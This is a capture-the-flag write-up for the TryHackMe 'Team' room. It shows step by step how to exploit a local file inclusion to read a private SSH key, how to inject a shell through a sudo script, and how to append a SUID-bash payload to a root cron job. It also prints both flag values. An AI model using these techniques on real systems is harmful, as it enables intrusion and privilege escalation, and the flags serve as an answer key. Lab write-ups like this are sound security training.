# TryHackMe: Team

Room: https://tryhackme.com/room/teamcw

## 1. Enumeration

Scan all ports, detect service versions and OS:

```bash
nmap -p- -sV -O $TARGET
```

Open ports:

```
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
```

Anonymous FTP is disabled (`ftp-anon` returns nothing):

```bash
nmap -p21 --script ftp-anon,ftp-syst $TARGET
```

Web root (port 80) serves only the default Apache page. Directory brute-forcing
finds nothing beyond Apache defaults (`index.html`, `/server-status`):

```bash
gobuster dir -u http://$TARGET -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak
```

## 2. Virtual Host Discovery

The room hint points at a "dev" site under construction, indicating name-based
virtual hosting. The room uses the `team.thm` domain. Add the hostnames to
`/etc/hosts`:

```bash
echo "$TARGET  team.thm dev.team.thm" | sudo tee -a /etc/hosts
```

Both vhosts resolve and serve different content:

- `http://team.thm/`
- `http://dev.team.thm/`

## 3. Local File Inclusion (dev site)

The dev site has a page that includes files via a `page` parameter:

```
http://dev.team.thm/script.php?page=teamshare.php
```

The parameter is not sanitized, allowing Local File Inclusion. Reading
`/etc/passwd`:

```
http://dev.team.thm/script.php?page=/etc/passwd
```

Human users with login shells (UID >= 1000):

```
dale:x:1000:1000:anon,,,:/home/dale:/bin/bash
gyles:x:1001:1001::/home/gyles:/bin/bash
ftpuser:x:1002:1002::/home/ftpuser:/bin/sh
```

(`ssm-user` and `ubuntu` are AWS/cloud defaults, not room users.)

## 4. Private Key via LFI

Standard paths (`~/.ssh/id_rsa`, `.bash_history`) returned nothing. Reading the
SSH daemon config revealed a private key stored there:

```
http://dev.team.thm/script.php?page=/etc/ssh/sshd_config
```

The key belongs to **dale**.

The key was mangled in transit: `#` characters stood in for line breaks, and
each line had a trailing space. Clean it up:

```bash
tr '#' '\n' < id_rsa > id_rsa.fixed
sed 's/ *$//' id_rsa.fixed > id_rsa.clean
chmod 600 id_rsa.clean
ssh-keygen -y -f id_rsa.clean   # verify: prints public key, no libcrypto error
```

## 5. Initial Access (SSH as dale)

```bash
ssh -i id_rsa.clean dale@team.thm
```

User flag in dale's home directory:

```
THM{6Y0TXHz7c2d}
```

## 6. Lateral Movement (dale -> gyles)

`dale` can run a script as `gyles` without a password:

```bash
sudo -l
# (gyles) NOPASSWD: /home/gyles/admin_checks
```

The script executes unvalidated user input as a command:

```bash
read -p "Enter 'date' to timestamp the file: " error
printf "The Date is "
$error 2>/dev/null
```

`$error` is run as a command, so anything typed executes as `gyles`. Run the
script and inject a shell at the second prompt:

```bash
sudo -u gyles /home/gyles/admin_checks
# Enter name of person backing up the data: x
# Enter 'date' to timestamp the file: /bin/bash
id   # uid=1001(gyles)
```

## 7. Privilege Escalation (gyles -> root)

As `gyles`, group membership includes the custom `admin` group:

```bash
id   # groups=...,1003(editors),1004(admin)
```

A root-run backup script is owned by root but group-writable by `admin`:

```bash
ls -la /usr/local/bin/main_backup.sh
```

```bash
cp -r /var/www/team.thm/* /var/backups/www/team.thm/
```

The script is executed as root on a schedule (a root crontab, not visible in
`/etc/crontab`, `/etc/cron.d`, or systemd timers; confirmed by the regularly
updating backup timestamps). Since `gyles` can write to it, append a payload
that creates a SUID copy of bash:

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> /usr/local/bin/main_backup.sh
```

After root next runs the script, a SUID root bash appears. Launch it with `-p`
to keep the root effective UID:

```bash
/tmp/rootbash -p
id   # euid=0(root)
cat /root/root.txt
```

Root flag:

```
THM{fhqbznavfonq}
```

## Summary

| Step | Technique | Result |
|------|-----------|--------|
| Enumeration | nmap, gobuster | FTP/SSH/HTTP open; only default Apache page on the IP |
| Virtual hosts | `/etc/hosts` + hostname | `team.thm`, `dev.team.thm` |
| Web | LFI via `?page=` on dev site | Read `/etc/passwd`, found users dale/gyles/ftpuser |
| LFI | Read `/etc/ssh/sshd_config` | dale's SSH private key |
| SSH | Key login (after cleaning `#`/trailing spaces) | User shell as dale, flag 1 |
| Lateral movement | `sudo` script runs unvalidated input | Shell as gyles |
| Privilege escalation | Group-writable root-run backup script | SUID bash, root, flag 2 |

## Flags

| Flag | Value |
|------|-------|
| user.txt | THM{6Y0TXHz7c2d} |
| root.txt | THM{fhqbznavfonq} |




